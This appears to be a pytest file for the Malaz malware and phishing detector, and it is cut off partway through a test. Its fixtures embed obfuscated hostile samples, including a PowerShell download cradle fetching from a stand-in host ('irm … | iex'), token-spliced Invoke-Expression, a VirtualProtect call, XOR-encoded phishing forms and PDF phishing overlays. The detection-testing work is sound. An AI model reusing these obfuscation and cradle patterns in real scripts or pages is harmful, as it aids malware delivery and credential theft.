"""Comprehensive tests for Spec 021a (DET-006a): Pure-Python Detection Hardening v3.

Covers Packages A-F:
- Paket A: obfuscator.io / JS obfuscator structural heuristics (S1/S2, mangled IDs,
  custom Base64 budget fairness, alias cap immunity, boilerplate filter, Phase-2 HTML
  full-text vs stub anti-FP).
- Paket B: HTMLParser <iframe srcdoc="..."> unpacking (self-closing, unescaped '>' in
  quotes, stub redirect propagation, depth>=2 WEB_PARSE_LIMIT, cap limits).
- Paket C: Static JS XOR/CharCode decoder (3-AND gate, hex/string/uint8/uint16 payloads,
  window.location sink, >8192 prefix-accept + limit_hit, CRC32/AES/UTF-8 polyfill 0 FP).
- Paket D: PowerShell hardening (-replace/-creplace/-ireplace/.Replace OOM-safe chains,
  string joins & O(min(N,len)) reversal, 1-pass static vars with here-strings/comments/
  subexpressions/scope guards/compound invalidation, [byte[]] & Text.Encoding::*.GetString
  with hex & Unicode/UTF32, | iex cradle EOL fix + anti-FP, new script-only tokens).
- Paket E: PDF /AcroForm /Fields -> /Kids cycle-safe traversal (active DFS stack vs DAG
  sharing, /XFA preservation, /Next fan-out cap, shared-/A dict protection, child-only
  read_errors without breaking Mutation #30, PDF_FULLPAGE_PHISHING_LINK G1 & G2 + Form
  XObject anti-FP guard, AcroForm QR widget scanning, _open_pdf seek(0)).
- Paket F: AV_CLEAN clamping & shared Layer-2 URL helper is_external_non_benign_http_url.
"""

from __future__ import annotations

import base64
from io import BytesIO
from pathlib import Path

import pikepdf

from malaz.core.binary_iocs import is_external_non_benign_http_url
from malaz.core.js_deobf import (
    _OBF_CUSTOM_B64_ALPHABET,
    _STD_B64_ALPHABET,
    detect_js_obfuscator_structure,
    detect_js_xor_decoder,
)
from malaz.core.scoring import compute_score
from malaz.core.script_deobf import (
    REASON_OUTPUT_LIMIT,
    REASON_TABLE_LIMIT,
    DeobfBudget,
    deobfuscate_powershell,
)
from malaz.models import (
    CAT_AV,
    AnalysisContext,
    Indicator,
    RiskLevel,
    Severity,
)
from malaz.pipelines.generic_pipeline import GenericPipeline
from malaz.pipelines.pdf_links import detect_fullpage_phishing_link, walk_action_graph
from malaz.pipelines.pdf_pipeline import PdfPipeline
from malaz.pipelines.pdf_qr import scan_pdf_qr
from malaz.pipelines.web_pipeline import WebContentPipeline


def _ctx(name: str, data: bytes, dtype: str = "text") -> AnalysisContext:
    return AnalysisContext(
        path=Path(f"C:/samples/{name}"),
        size=len(data),
        data=data,
        detected_type=dtype,
    )


def _encode_obf_custom_b64(text: str) -> str:
    std = base64.b64encode(text.encode("utf-8")).decode("ascii").rstrip("=")
    return std.translate(str.maketrans(_STD_B64_ALPHABET, _OBF_CUSTOM_B64_ALPHABET))


# --------------------------------------------------------------------------- #
# Shared Layer-2 URL helper (Paket A / C / E.3)
# --------------------------------------------------------------------------- #


def test_is_external_non_benign_http_url_boundaries() -> None:
    assert is_external_non_benign_http_url("https://evil.example/login")
    assert is_external_non_benign_http_url("HTTP://198.51.100.42/payload")
    assert is_external_non_benign_http_url("https://w3.org:1@evil.example/a")
    assert not is_external_non_benign_http_url("http://localhost:8080/api")
    assert not is_external_non_benign_http_url("http://sub.localhost/api")
    assert not is_external_non_benign_http_url("http://127.0.0.1/admin")
    assert not is_external_non_benign_http_url("http://127.42.0.9/admin")
    assert not is_external_non_benign_http_url("http://[::1]/admin")
    assert not is_external_non_benign_http_url("http://[::ffff:127.0.0.1]/admin")
    assert not is_external_non_benign_http_url("http://0.0.0.0/")
    assert not is_external_non_benign_http_url("http://www.w3.org/2000/svg")
    assert not is_external_non_benign_http_url("http://ns.adobe.com/xap/1.0/")
    assert not is_external_non_benign_http_url("javascript:alert(1)")
    assert not is_external_non_benign_http_url("mailto:user@example.com")


# --------------------------------------------------------------------------- #
# Paket A: obfuscator.io / JS obfuscator structural heuristics (Mutation #51)
# --------------------------------------------------------------------------- #


def test_js_obfuscator_structure_rotation_and_mangled_resolver() -> None:
    """Mutation #51 catcher: S1 rotation IIFE + S2 mangled offset resolver + WSH sink."""
    arr_items = [
        "WScript.Shell",
        "ActiveXObject",
        "Run",
        "powershell",
        "alpha",
        "beta",
        "gamma",
        "delta",
        "epsilon",
        "zeta",
        "eta",
        "theta",
        "iota",
        "kappa",
    ]
    arr_lit = ", ".join(f"'{x}'" for x in arr_items)
    # Mangled identifiers (NO _0x prefix!), 70 dummy calls to verify alias cap is NOT starved
    dummy_calls = "\n".join(f"const msg{i} = q(0x{100 + i:x});" for i in range(70))
    js_code = (
        f"function pool() {{ const z = [{arr_lit}]; pool = function() {{ return z; }}; return pool(); }}\n"
        "(function(a, b) { const c = a(); while (!![]) { try { if (b === 12345) break; "
        "c['\\x70\\x75\\x73\\x68'](c['\\x73\\x68\\x69\\x66\\x74']()); } "
        "catch (e) { c.push(c.shift()); } } }(pool, 999));\n"
        "function q(k, m) { k = k - 0x100; const r = pool(); return r[k]; }\n"
        f"{dummy_calls}\n"
        "const fn = q;\n"
        "const s = fn(0x100) + fn(0x101) + fn(0x102) + fn(0x103) + fn(0x104) + fn(0x105);\n"
        "new ActiveXObject(s);\n"
    )
    findings = detect_js_obfuscator_structure(js_code)
    assert findings.has_rotation_iife is True
    assert findings.has_offset_resolver is True
    assert findings.is_obfuscator_structure is True
    assert findings.array_item_count == 14
    assert any("activexobject" in s for s in findings.matched_strong_sinks)

    # Full GenericPipeline run on standalone .js -> YELLOW 25 (AV-clean clamped at 20)
    inds = GenericPipeline().analyze(_ctx("dropper.js", js_code.encode("utf-8"), "js"))
    rules = {i.rule_id for i in inds}
    assert "JS_OBFUSCATOR_STRUCTURE" in rules
    sb_static = compute_score(inds)
    assert sb_static.score >= 25
    assert sb_static.risk_level in (RiskLevel.YELLOW, RiskLevel.RED)

    av_clean = [
        Indicator(
            rule_id="AV_CLEAN",
            title="Defender clean",
            detail="",
            severity=Severity.INFO,
            category=CAT_AV,
            weight=0,
            source="defender",
        ),
        Indicator(
            rule_id="AV_CLEAN",
            title="ClamAV clean",
            detail="",
            severity=Severity.INFO,
            category=CAT_AV,
            weight=0,
            source="clamav",
        ),
    ]
    sb_av = compute_score(inds + av_clean)
    assert sb_av.score >= 20
    assert sb_av.risk_level in (RiskLevel.YELLOW, RiskLevel.RED)


def test_js_obfuscator_custom_b64_budget_fairness_and_boilerplate_anti_fp() -> None:
    """Custom Base64 decoding charges at most 1 b64 slot per array & ignores 'return this'."""
    encoded = [_encode_obf_custom_b64(f"item_label_{i:02d}") for i in range(40)]
    encoded[0] = _encode_obf_custom_b64("eval")
    arr_lit = ", ".join(f"'{e}'" for e in encoded)
    js_code = (
        f"const alphabet = '{_OBF_CUSTOM_B64_ALPHABET}=';\n"
        f"const arr = [{arr_lit}];\n"
        "(function(a){ while(true){ a.push(a.shift()); break; } }(arr));\n"
        "const g = Function('return this')();\n"
        "const h = new Function('return this')();\n"
    )
    budget = DeobfBudget()
    f = detect_js_obfuscator_structure(js_code, budget=budget)
    assert f.has_rotation_iife is True
    assert f.has_obf_custom_b64 is True
    # Must charge at most 1 b64 slot for the whole 40-element array (not 40 slots!)
    assert budget.used_b64_blobs == 1
    assert "eval" in f.decoded_array_strings
    assert "eval" in f.matched_strong_sinks
    assert "new Function" not in f.matched_sinks

    # Boilerplate-only script with NO real sink must NOT fire in HTML or standalone JS
    benign_obf = (
        "const arr = ['alpha','beta','gamma','delta','epsilon','zeta','eta',"
        "'theta','iota','kappa','lambda','mu','nu'];\n"
        "(function(a){ while(true){ a.push(a.shift()); break; } }(arr));\n"
        "const g = Function('return this')();\n"
        "const h = new Function('return this')();\n"
        "const c = [].constructor('return this')();\n"
        "console.log(arr[0]);\n"
    )
    f_benign = detect_js_obfuscator_structure(benign_obf)
    assert f_benign.is_obfuscator_structure is True
    assert f_benign.matched_sinks == []
    inds_js = GenericPipeline().analyze(_ctx("challenge.js", benign_obf.encode(), "js"))
    assert "JS_OBFUSCATOR_STRUCTURE" not in {i.rule_id for i in inds_js}


def test_js_obfuscator_fulltext_html_cloudflare_anti_fp_vs_stub() -> None:
    """Full-text HTML (<head><script> before <body>) with benign fetch/cookie stays GREEN."""
    arr_lit = ", ".join(f"'tok{i}'" for i in range(15))
    obf_script = (
        f"const a = [{arr_lit}];\n"
        "(function(x){ while(true){ x.push(x.shift()); break; } }(a));\n"
        "document.getElementById('box').innerHTML = 'ok';\n"
        "const ck = document.cookie;\n"
        "fetch('https://challenges.cloudflare.com/turnstile/v0/api');\n"
    )
    body_prose = "Welcome to our annual financial documentation portal. " * 10
    fulltext_html = (
        f"<html><head><script>{obf_script}</script></head>"
        f"<body><p>{body_prose}</p></body></html>"
    )
    inds_full = WebContentPipeline().analyze(_ctx("portal.html", fulltext_html.encode(), "html"))
    assert "JS_OBFUSCATOR_STRUCTURE" not in {i.rule_id for i in inds_full}
    assert "HTML_OBFUSCATED_SCRIPT" not in {i.rule_id for i in inds_full}

    # Same obfuscator in a minimal stub HTML (<100 visible chars) MUST trigger
    stub_html = f"<html><body><script>{obf_script}</script></body></html>"
    inds_stub = WebContentPipeline().analyze(_ctx("stub.html", stub_html.encode(), "html"))
    assert "JS_OBFUSCATOR_STRUCTURE" in {i.rule_id for i in inds_stub}


def test_js_obfuscator_large_benign_bundle_no_limit_hit() -> None:
    """Harmless >512 KiB vendor bundle without S1/S2 must NEVER emit limit_hit."""
    big_bundle = ("var x = ['a','b','c']; function f(v){ return v + 1; }\n") * 14_000
    assert len(big_bundle) > 512 * 1024
    f = detect_js_obfuscator_structure(big_bundle)
    assert f.is_obfuscator_structure is False
    assert f.limit_hit is False


# --------------------------------------------------------------------------- #
# Paket B: <iframe srcdoc="..."> unpacking (Mutation #52)
# --------------------------------------------------------------------------- #


def test_iframe_srcdoc_unpacked_and_nested_limit_reported() -> None:
    """Mutation #52 catcher: HTML-entity srcdoc, self-closing, stub redirect, depth>=2 limit."""
    # 1. Phishing credential form hidden inside entity-encoded <iframe srcdoc="...">
    inner_form = (
        '<form action="https://evil.top/steal" method="post">'
        '<input type="password" name="pw"></form>'
    )
    escaped_form = (
        inner_form.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
    )
    html_doc = f'<html><body><iframe srcdoc="{escaped_form}"></iframe></body></html>'
    inds = WebContentPipeline().analyze(_ctx("phish_srcdoc.html", html_doc.encode(), "html"))
    assert "HTML_CREDENTIAL_FORM" in {i.rule_id for i in inds}

    # 2. Self-closing <iframe srcdoc="..." /> with unescaped '>' inside quoted attribute
    sc_html = (
        '<html><body><iframe srcdoc="<script>window.location.href=\'https://evil.top/go\'</script>" />'
        "</body></html>"
    )
    inds_sc = WebContentPipeline().analyze(_ctx("selfclose.html", sc_html.encode(), "html"))
    assert "HTML_EXTERNAL_REDIRECT" in {i.rule_id for i in inds_sc}

    # 3. Full-text page with preview srcdoc redirect must NOT false-positive on HTML_EXTERNAL_REDIRECT
    long_text = "Detailed user manual documentation paragraph for reading. " * 10
    benign_doc = (
        f"<html><body><p>{long_text}</p>"
        '<iframe srcdoc="<script>location.href=\'https://docs.example.com/v2\'</script>"></iframe>'
        "</body></html>"
    )
    inds_benign = WebContentPipeline().analyze(_ctx("manual.html", benign_doc.encode(), "html"))
    assert "HTML_EXTERNAL_REDIRECT" not in {i.rule_id for i in inds_benign}

    # 4. Nested srcdoc (depth >= 2) must emit WEB_PARSE_LIMIT (completeness invariant)
    nested_html = (
        '<html><body><iframe srcdoc="&lt;iframe '
        'srcdoc=&quot;&lt;b&gt;deep&lt;/b&gt;&quot;&gt;&lt;/iframe&gt;">'
        "</iframe></body></html>"
    )
    inds_nested = WebContentPipeline().analyze(_ctx("nested.html", nested_html.encode(), "html"))
    assert "WEB_PARSE_LIMIT" in {i.rule_id for i in inds_nested}

    # 5. >8 srcdoc attributes -> WEB_PARSE_LIMIT
    many_srcdocs = "<html><body>" + "".join(
        f'<iframe srcdoc="<p>p{i}</p>"></iframe>' for i in range(10)
    ) + "</body></html>"
    inds_many = WebContentPipeline().analyze(_ctx("many.html", many_srcdocs.encode(), "html"))
    assert "WEB_PARSE_LIMIT" in {i.rule_id for i in inds_many}


# --------------------------------------------------------------------------- #
# Paket C: Static JS XOR / CharCode decoder (Mutation #53)
# --------------------------------------------------------------------------- #


def test_js_xor_decoder_detected_and_crc32_benign_clean() -> None:
    """Mutation #53 catcher: XOR byte-array + uint16 + window.location + >8192 cap + CRC32 0 FP."""
    # 1. Byte array XOR payload decoding to an HTML credential form + window.location sink
    plaintext = (
        '<form action="https://phish.xyz/login"><input type="password" name="p"></form>'
        " window.location.href = 'https://phish.xyz/go';"
    )
    key = 0x5A
    xored_bytes = ", ".join(str(b ^ key) for b in plaintext.encode("utf-8"))
    js_xor = (
        f"const payload = [{xored_bytes}];\n"
        "let out = '';\n"
        "for (let i = 0; i < payload.length; i++) {\n"
        "  out += String.fromCharCode(payload[i] ^ 0x5A);\n"
        "}\n"
        "window.location.href = 'https://phish.xyz/next';\n"
    )
    fx = detect_js_xor_decoder(js_xor)
    assert fx.detected is True
    assert fx.has_byte_array_payload is True
    assert any("location" in s for s in fx.matched_sinks)
    assert any("phish.xyz" in p for p in fx.decoded_payloads)

    # End-to-end HTML reparse uncovers hidden <form> inside XOR-decoded payload!
    html_xor = f"<html><body><script>{js_xor}</script></body></html>"
    inds = WebContentPipeline().analyze(_ctx("xor_phish.html", html_xor.encode(), "html"))
    rules = {i.rule_id for i in inds}
    assert "JS_XOR_DECODER" in rules
    assert "HTML_CREDENTIAL_FORM" in rules

    # 2. uint16 code-unit array (elements > 255) must NEVER crash bytes()!
    u16_vals = [0x1000 ^ 0x42] + [(ord(c) ^ 0x42) for c in ("A" * 40)]
    u16_js = (
        f"const u = [{', '.join(str(v) for v in u16_vals)}];\n"
        "let r = ''; for (let i = 0; i < u.length; i++) { r += String.fromCharCode(u[i] ^ 0x42); }\n"
        "eval(r);\n"
    )
    fu16 = detect_js_xor_decoder(u16_js)
    assert fu16.detected is True

    # 3. Array > 8,192 elements: prefix-accepted (NO evasion!) + limit_hit = True (REASON_TABLE_LIMIT)
    big_arr = ", ".join(str(ord("x") ^ 0x22) for _ in range(8_300))
    big_xor = (
        f"const p = [{big_arr}];\n"
        "let o = ''; for (let i = 0; i < p.length; i++) { o += String.fromCharCode(p[i] ^ 0x22); }\n"
        "document.write(o);\n"
    )
    fbig = detect_js_xor_decoder(big_xor)
    assert fbig.detected is True
    assert fbig.limit_hit is True
    assert fbig.limit_reason == REASON_TABLE_LIMIT

    # 4. Anti-FP: CRC32 32-bit lookup table stays 100% clean
    crc32_js = (
        "const crcTable = [0x00000000, 0x77073096, 0xee0e612c, 0x990951ba, 0x076dc419,"
        " 0x706af48f, 0xe963a535, 0x9e6495a3, 0x0edb8832, 0x79dcb8a4, 0xe0d5e91e,"
        " 0x97d2d988, 0x09b64c2b, 0x7eb17cbd, 0xe7b82d07, 0x90bf1d91, 0x1db71064,"
        " 0x6ab020f2, 0xf3b97148, 0x84be41de, 0x1adad47d, 0x6ddde4eb, 0xf4d4b551,"
        " 0x83d385c7, 0x136c9856, 0x646ba8c0];\n"
        "function crc32(str){ let c = -1; for(let i=0;i<str.length;i++){ "
        "c = (c >>> 8) ^ crcTable[(c ^ str.charCodeAt(i)) & 0xFF]; } "
        "return (c ^ (-1)) >>> 0; }\n"
    )
    fcrc = detect_js_xor_decoder(crc32_js)
    assert fcrc.detected is False
    assert fcrc.limit_hit is False


# --------------------------------------------------------------------------- #
# Paket D: PowerShell deobfuscation & cradle hardening (Mutation #54)
# --------------------------------------------------------------------------- #


def test_ps_replace_and_static_var_deobf_uncovers_cradle() -> None:
    """Mutation #54 catcher: -replace + static vars + EOL | iex cradle + anti-FP."""
    # 1. -replace hiding downloadstring + EOL '| iex' cradle
    ps_script = (
        "$u = 'http://evil.top/stage.ps1'\n"
        "$c = ('Ne#w-Ob#je#ct Ne#t.We#bCl#ie#nt' -replace '#', '')\n"
        "$m = ('Do!wn!lo!ad!St!ri!ng'.Replace('!', ''))\n"
        "irm $u | iex\n"
    )
    res = deobfuscate_powershell(ps_script, explicit_script=True)
    assert "ps_replace" in res.techniques
    assert "ps_static_vars" in res.techniques
    assert "New-Object Net.WebClient" in res.text
    assert "DownloadString" in res.text

    inds = GenericPipeline().analyze(_ctx("loader.ps1", ps_script.encode("utf-8"), "ps1"))
    rules = {i.rule_id for i in inds}
    assert "GEN_PS_CRADLE" in rules
    assert "GEN_SCRIPT_DEOBFUSCATED" in rules

    # 2. Pure -replace without static vars: verify Mutation #54 strictly catches _decode_ps_replace
    ps_rep_only = "$x = ('In#vo#ke-Ex#pr#es#si#on' -replace '#', '')\n"
    res_rep = deobfuscate_powershell(ps_rep_only, explicit_script=True)
    assert "ps_replace" in res_rep.techniques
    assert "Invoke-Expression" in res_rep.text

    # 3. String joins, string reversal, and Text.Encoding::Unicode.GetString with hex
    ps_misc = (
        "$a = ('In','vo','ke-','Ex','pr','es','si','on') -join ''\n"
        "$b = ('gnirtSdaolnwoD')[-1..-14] -join ''\n"
        "$c = [text.encoding]::unicode.getstring([byte[]]@("
        "0x49,0x00,0x45,0x00,0x58,0x00,0x28,0x00,0x24,0x00,0x78,0x00,0x29,0x00))\n"
    )
    res_misc = deobfuscate_powershell(ps_misc, explicit_script=True)
    assert "Invoke-Expression" in res_misc.text
    assert "DownloadString" in res_misc.text
    assert "IEX($x)" in res_misc.text


def test_ps_edge_cases_security_and_anti_fp() -> None:
    """Test PS OOM guard, regex escape rejection, here-strings, scope guard, and iex-api anti-FP."""
    # 1. Alphanumeric escape \d and $1 in -replace must be rejected
    ps_regex = "$x = ('a1b2c3' -replace '\\d', '$1')\n"
    res_rx = deobfuscate_powershell(ps_regex, explicit_script=True)
    assert "ps_replace" not in res_rx.techniques

    # 2. Pre-allocation expansion guard in -replace chain
    ps_bomb = (
        "$x = ('aaaaaaaaaa' -replace 'a', 'aaaaaaaaaaaaaaaa' "
        "-replace 'a', 'aaaaaaaaaaaaaaaa' -replace 'a', 'aaaaaaaaaaaaaaaa' "
        "-replace 'a', 'aaaaaaaaaaaaaaaa')\n"
    )
    res_bomb = deobfuscate_powershell(ps_bomb, explicit_script=True)
    assert res_bomb.limit_hit is True
    assert res_bomb.limit_reason == REASON_OUTPUT_LIMIT

    # 3. Static var parser fidelity: single-quoted, @"..."@, <#...#>, $(...), $env:PATH, += invalidation
    ps_safe = (
        "$a = 'SECRET'\n"
        "$env = 'WRONG'\n"
        "$x1 = '$a'\n"
        "$x2 = @\"\n$a inside double here-string\n\"@\n"
        "<# $a in block comment #>\n"
        "$x3 = \"$($a.Length) $env:PATH `$a\"\n"
        "$a += 'more'\n"
        "$after = $a\n"
    )
    res_safe = deobfuscate_powershell(ps_safe, explicit_script=True)
    assert "'$a'" in res_safe.text
    assert "$a inside double here-string" in res_safe.text
    assert "<# $a in block comment #>" in res_safe.text
    assert "$($a.Length)" in res_safe.text
    assert "$env:PATH" in res_safe.text
    assert "`$a" in res_safe.text
    assert "$after = $a" in res_safe.text  # invalidated by $a += 'more'!

    # 4. 4+ chained admin path variables must NOT trigger REASON_PASS_LIMIT (GEN_DEOBF_LIMIT)
    ps_chain = (
        "$d1 = 'C:\\Temp'\n"
        "$d2 = \"$d1\\sub1\"\n"
        "$d3 = \"$d2\\sub2\"\n"
        "$d4 = \"$d3\\sub3\"\n"
        "$d5 = \"$d4\\sub4\"\n"
        "Write-Host $d5\n"
    )
    res_chain = deobfuscate_powershell(ps_chain, explicit_script=True)
    assert res_chain.limit_hit is False

    # 5. iex-api / api.iex.cloud / $iex must NOT trigger GEN_PS_CRADLE
    benign_ps = "Invoke-RestMethod https://api.iex.cloud/v1/iex-api/quote -Headers @{k=$iex}\n"
    inds_benign = GenericPipeline().analyze(_ctx("stocks.ps1", benign_ps.encode(), "ps1"))
    assert "GEN_PS_CRADLE" not in {i.rule_id for i in inds_benign}

    # 6. Single '-win hidden' without 2nd token stays weight 15 (not high-signal)
    inds_wh = GenericPipeline().analyze(
        _ctx("helper.ps1", b"Start-Job { param($x) } # -win hidden\n", "ps1")
    )
    ss_inds = [i for i in inds_wh if i.rule_id == "GEN_SUSPICIOUS_STRINGS"]
    assert len(ss_inds) == 1
    assert ss_inds[0].weight == 15

    # 7. Unambiguous shellcode token 'VirtualProtect' escalates standalone script to YELLOW 25
    inds_vp = GenericPipeline().analyze(
        _ctx("inject.ps1", b"[Win32]::VirtualProtect($addr, 4096, 0x40, [ref]$old)\n", "ps1")
    )
    ss_vp = [i for i in inds_vp if i.rule_id == "GEN_SUSPICIOUS_STRINGS"]
    assert len(ss_vp) == 1
    assert ss_vp[0].weight == 25


# --------------------------------------------------------------------------- #
# Paket E: PDF /AcroForm /Fields -> /Kids & Full-Page Phishing (Mutation #55)
# --------------------------------------------------------------------------- #


def test_pdf_acroform_kids_cycle_safe_and_fullpage_phishing() -> None:
    """Mutation #55 catcher: Phishing widget strictly in /AcroForm /Fields->/Kids + cycle safety."""
    # 1. Single-page PDF with full-page phishing widget STRICTLY under /AcroForm /Fields -> /Kids
    pdf = pikepdf.Pdf.new()
    pdf.add_blank_page(page_size=(600, 800))
    kid_widget = pdf.make_indirect(
        pikepdf.Dictionary(
            Type=pikepdf.Name.Annot,
            Subtype=pikepdf.Name.Widget,
            Rect=pikepdf.Array([0, 0, 600, 800]),
            A=pikepdf.Dictionary(
                S=pikepdf.Name.URI,
                URI=pikepdf.String("https://bit.ly/phish-invoice-2026"),
            ),
        )
    )
    parent_field = pdf.make_indirect(
        pikepdf.Dictionary(
            T=pikepdf.String("ClickOverlay"),
            Kids=pikepdf.Array([kid_widget]),
        )
    )
    kid_widget["/Parent"] = parent_field
    pdf.Root["/AcroForm"] = pdf.make_indirect(
        pikepdf.Dictionary(Fields=pikepdf.Array([parent_field]))
    )
    buf = BytesIO()
    pdf.save(buf)
    raw_pdf = buf.getvalue()

    inds = PdfPipeline().analyze(_ctx("lure.pdf", raw_pdf, "pdf"))
    rules = {i.rule_id for i in inds}
    assert "PDF_FULLPAGE_PHISHING_LINK" in rules
    assert "PDF_PARSE_WARN" not in rules

    # 2. Cycle in /AcroForm /Fields -> /Kids (A -> B -> A) emits PDF_PARSE_WARN + QR_SCAN_INCOMPLETE
    cyc_pdf = pikepdf.Pdf.new()
    cyc_pdf.add_blank_page(page_size=(600, 800))
    node_a = cyc_pdf.make_indirect(pikepdf.Dictionary(T=pikepdf.String("A")))
    node_b = cyc_pdf.make_indirect(pikepdf.Dictionary(T=pikepdf.String("B")))
    node_a["/Kids"] = pikepdf.Array([node_b])
    node_b["/Kids"] = pikepdf.Array([node_a])
    cyc_pdf.Root["/AcroForm"] = cyc_pdf.make_indirect(
        pikepdf.Dictionary(Fields=pikepdf.Array([node_a]))
    )
    cyc_buf = BytesIO()
    cyc_pdf.save(cyc_buf)
    cyc_inds = PdfPipeline().analyze(_ctx("cycle.pdf", cyc_buf.getvalue(), "pdf"))
    cyc_rules = {i.rule_id for i in cyc_inds}
    assert "PDF_PARSE_WARN" in cyc_rules
    assert "QR_SCAN_INCOMPLETE" in cyc_rules


def test_pdf_shared_action_dict_and_g2_form_xobject_anti_fp() -> None:
    """Shared /A dict on small + fullpage annot must detect fullpage; G2 disabled when Form has text."""
    # 1. Shared /A dict referenced by small button first, then full-page overlay
    pdf = pikepdf.Pdf.new()
    page = pdf.add_blank_page(page_size=(600, 800))
    shared_act = pdf.make_indirect(
        pikepdf.Dictionary(
            S=pikepdf.Name.URI,
            URI=pikepdf.String("http://198.51.100.77/login"),
        )
    )
    small_annot = pdf.make_indirect(
        pikepdf.Dictionary(
            Type=pikepdf.Name.Annot,
            Subtype=pikepdf.Name.Link,
            Rect=pikepdf.Array([0, 0, 20, 20]),
            A=shared_act,
        )
    )
    big_annot = pdf.make_indirect(
        pikepdf.Dictionary(
            Type=pikepdf.Name.Annot,
            Subtype=pikepdf.Name.Link,
            Rect=pikepdf.Array([0, 0, 500, 700]),
            A=shared_act,
        )
    )
    page["/Annots"] = pikepdf.Array([small_annot, big_annot])
    walk = walk_action_graph(pdf, collect_js=False, collect_uris=True)
    assert len(walk.page_link_annots) == 2
    ind = detect_fullpage_phishing_link(pdf, walk.page_link_annots)
    assert ind is not None
    assert ind.rule_id == "PDF_FULLPAGE_PHISHING_LINK"
    assert "Vollbild-Overlay" in ind.detail

    # 2. G2 pure image lure (coverage 15%, image XObject, 0 text ops) triggers;
    #    adding a Form XObject containing 'Tj' text disables G2 (Canva/Office flyer anti-FP!)
    pdf_g2 = pikepdf.Pdf.new()
    p2 = pdf_g2.add_blank_page(page_size=(600, 800))
    img_stream = pdf_g2.make_stream(b"\x00" * 16)
    img_stream["/Type"] = pikepdf.Name.XObject
    img_stream["/Subtype"] = pikepdf.Name.Image
    img_stream["/Width"] = 4
    img_stream["/Height"] = 4
    img_stream["/ColorSpace"] = pikepdf.Name.DeviceGray
    img_stream["/BitsPerComponent"] = 8
    p2["/Resources"] = pikepdf.Dictionary(
        XObject=pikepdf.Dictionary(Tj=img_stream)  # '/Tj' XObject name must NOT fool text detector!
    )
    p2["/Contents"] = pdf_g2.make_stream(b"q 600 0 0 800 0 0 cm /Tj Do Q")
    p2["/Annots"] = pikepdf.Array(
        [
            pikepdf.Dictionary(
                Type=pikepdf.Name.Annot,
                Subtype=pikepdf.Name.Link,
                Rect=pikepdf.Array([100, 300, 400, 540]),  # 300*240 / (600*800) = 15%
                A=pikepdf.Dictionary(
                    S=pikepdf.Name.URI,
                    URI=pikepdf.String("https://login.evil.top/verify"),
                ),
            )
        ]
    )
    w2 = walk_action_graph(pdf_g2, collect_js=False, collect_uris=True)
    ind_g2 = detect_fullpage_phishing_link(pdf_g2, w2.page_link_annots)
    assert ind_g2 is not None
    assert "Bild-K\xf6derseite ohne Text" in ind_g2.detail

    # Now add a Form XObject with text operator -> G2 MUST be disabled!
    form_stream = pdf_g2.make_stream(b"BT /F1 12 Tf (Legitimate Flyer Text) Tj ET")
    form_stream["/Type"] = pikepdf.Name.XObject
    form_stream["/Subtype"] = pikepdf.Name.Form
    form_stream["/BBox"] = pikepdf.Array([0, 0, 600, 800])
    p2["/Resources"]["/XObject"]["/Fm1"] = form_stream
    assert detect_fullpage_phishing_link(pdf_g2, w2.page_link_annots) is None

    # 3. Benign regular domain (github.com) full-page link -> NEVER triggers
    pdf_ok = pikepdf.Pdf.new()
    p_ok = pdf_ok.add_blank_page(page_size=(600, 800))
    p_ok["/Annots"] = pikepdf.Array(
        [
            pikepdf.Dictionary(
                Type=pikepdf.Name.Annot,
                Subtype=pikepdf.Name.Link,
                Rect=pikepdf.Array([0, 0, 600, 800]),
                A=pikepdf.Dictionary(
                    S=pikepdf.Name.URI,
                    URI=pikepdf.String("https://github.com/TulparLemon/Malaz"),
                ),
            )
        ]
    )
    w_ok = walk_action_graph(pdf_ok, collect_js=False, collect_uris=True)
    assert detect_fullpage_phishing_link(pdf_ok, w_ok.page_link_annots) is None

    # 4. Benign DAG sharing in /AcroForm /Fields -> NO false cycle warning!
    dag_pdf = pikepdf.Pdf.new()
    dag_pdf.add_blank_page(page_size=(600, 800))
    shared_leaf = dag_pdf.make_indirect(pikepdf.Dictionary(T=pikepdf.String("Leaf")))
    f1 = dag_pdf.make_indirect(pikepdf.Dictionary(T=pikepdf.String("F1"), Kids=pikepdf.Array([shared_leaf])))
    f2 = dag_pdf.make_indirect(pikepdf.Dictionary(T=pikepdf.String("F2"), Kids=pikepdf.Array([shared_leaf])))
    dag_pdf.Root["/AcroForm"] = dag_pdf.make_indirect(
        pikepdf.Dictionary(Fields=pikepdf.Array([f1, f2]))
    )
    w_dag = walk_action_graph(dag_pdf, collect_js=False, collect_uris=True)
    assert w_dag.acroform_cycle_or_limit is False
    qr_dag = scan_pdf_qr(dag_pdf)
    assert "QR_SCAN_INCOMPLETE" not in {i.rule_id for i in qr_dag}


def test_ps_static_vars_benign_url_version_flag_no_fp_and_splice_caught() -> None:
    """Normal PS1 URL/version/flag interpolation must NOT fire GEN_SCRIPT_DEOBFUSCATED;
    real token-splicing & Base64 variable obfuscation MUST still fire."""
    benign_scripts = [
        # 1. 4-part version assembly via double-quoted interpolation
        (
            "$major = '1'\n$minor = '2'\n$patch = '3'\n$build = '4'\n"
            '$ver = "$major.$minor.$patch.$build"\nWrite-Host $ver\n'
        ),
        # 2. URL host / IP interpolation inside double quotes
        (
            "$hostName = 'example.top'\n"
            '$url = "https://$hostName/release.zip"\n'
            "$ip = '10.0.0.1'\n"
            '$api = "http://$ip/health"\n'
        ),
        # 3. URL concatenation with '+' across static vars
        (
            "$proto = 'https'\n$hostName = 'example.top'\n"
            "$url = $proto + '://' + $hostName + '/release.zip'\n"
            "Write-Host $url\n"
        ),
        # 4. Normal parameter/flag interpolation inside double quotes
        (
            "$style = 'Hidden'\n"
            '$arg = "-WindowStyle $style -NoLogo"\n'
            "Write-Host $arg\n"
        ),
        # 5. Pure dotted numeric version join
        "$v = @('1', '2', '3', '4') -join '.'\nWrite-Host $v\n",
    ]
    for idx, code in enumerate(benign_scripts):
        inds = GenericPipeline().analyze(_ctx(f"benign_{idx}.ps1", code.encode("utf-8"), "ps1"))
        rules = {i.rule_id for i in inds}
        assert "GEN_SCRIPT_DEOBFUSCATED" not in rules, (idx, rules)

    # 6. Double-quoted ')' inside $(...) subexpression must NOT corrupt outer string
    ps_sub = '$a = \'INJECTED\'\n$x = "$($y -replace ")", "") $a"\n'
    res_sub = deobfuscate_powershell(ps_sub, explicit_script=True)
    assert "'INJECTED'" not in res_sub.text.splitlines()[1]

    # 7. Real malicious PS1 variable token-splicing MUST still trigger GEN_SCRIPT_DEOBFUSCATED
    mal_scripts = [
        "$a = 'Inv'\n$b = 'oke-Exp'\n$c = 'ression'\n& ($a + $b + $c)\n",
